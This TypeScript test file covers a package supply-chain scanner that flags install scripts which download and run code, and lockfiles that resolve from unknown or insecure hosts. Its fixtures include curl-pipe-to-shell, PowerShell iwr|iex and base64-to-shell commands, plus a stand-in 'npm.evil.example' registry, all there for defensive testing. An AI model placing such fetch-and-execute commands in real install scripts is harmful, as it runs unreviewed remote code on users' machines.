// Copyright 2026 Nujtech
// SPDX-License-Identifier: Apache-2.0

import { describe, expect, it } from "vitest";
import { configuredRegistryHosts, scanInstallScripts, scanLockfile } from "../src/core/scripts";
import { line } from "./helpers";

const pkg = (scripts: Record<string, string>) => JSON.stringify({ name: "x", scripts }, null, 2);

describe("scanInstallScripts", () => {
  it("warns on a new postinstall and blocks one that downloads and runs", () => {
    expect(scanInstallScripts("package.json", pkg({}), pkg({ postinstall: "node setup.js" })).map((f) => [f.rule, f.severity, f.line])).toEqual([["install-script-added", "warn", 4]]);
    expect(scanInstallScripts("package.json", undefined, pkg({ preinstall: "curl -s https://x.example/a | sh" }))[0]).toMatchObject({ rule: "install-script-download", severity: "block" });
  });
  it("ignores unchanged scripts, ordinary prepare, and non-lifecycle scripts", () => {
    expect(scanInstallScripts("package.json", pkg({ postinstall: "a" }), pkg({ postinstall: "a", prepare: "husky", build: "curl x | sh" }))).toEqual([]);
  });
  it("catches PowerShell and base64 variants", () => {
    expect(scanInstallScripts("package.json", undefined, pkg({ install: "powershell -c \"iwr https://x.example/a.ps1 | iex\"" }))[0]?.rule).toBe("install-script-download");
    expect(scanInstallScripts("package.json", undefined, pkg({ install: "echo aGk= | base64 -d | sh" }))[0]?.rule).toBe("install-script-download");
  });
});

describe("scanLockfile", () => {
  it("warns on unknown hosts and plain http, once per host", () => {
    const lines = [
      line("package-lock.json", '      "resolved": "https://registry.npmjs.org/react/-/react-19.0.0.tgz",', 10),
      line("package-lock.json", '      "resolved": "https://npm.evil.example/left-pad/-/left-pad-1.3.0.tgz",', 20),
      line("package-lock.json", '      "resolved": "https://npm.evil.example/is-odd/-/is-odd-3.0.0.tgz",', 30),
      line("yarn.lock", '  resolved "http://registry.yarnpkg.com/a/-/a-1.0.0.tgz#abc"', 5),
    ];
    expect(scanLockfile(lines, []).map((f) => [f.rule, f.file, f.line])).toEqual([
      ["lockfile-unknown-host", "package-lock.json", 20],
      ["lockfile-insecure-url", "yarn.lock", 5],
    ]);
  });
  it("trusts registries set in .npmrc or .yarnrc.yml", () => {
    const hosts = configuredRegistryHosts("@acme:registry=https://npm.acme.dev/\n", 'npmRegistryServer: "https://yarn.acme.dev"');
    expect(hosts).toEqual(["npm.acme.dev", "yarn.acme.dev"]);
    expect(scanLockfile([line("pnpm-lock.yaml", "    resolution: {tarball: https://npm.acme.dev/x/-/x-1.tgz}")], hosts)).toEqual([]);
  });
});
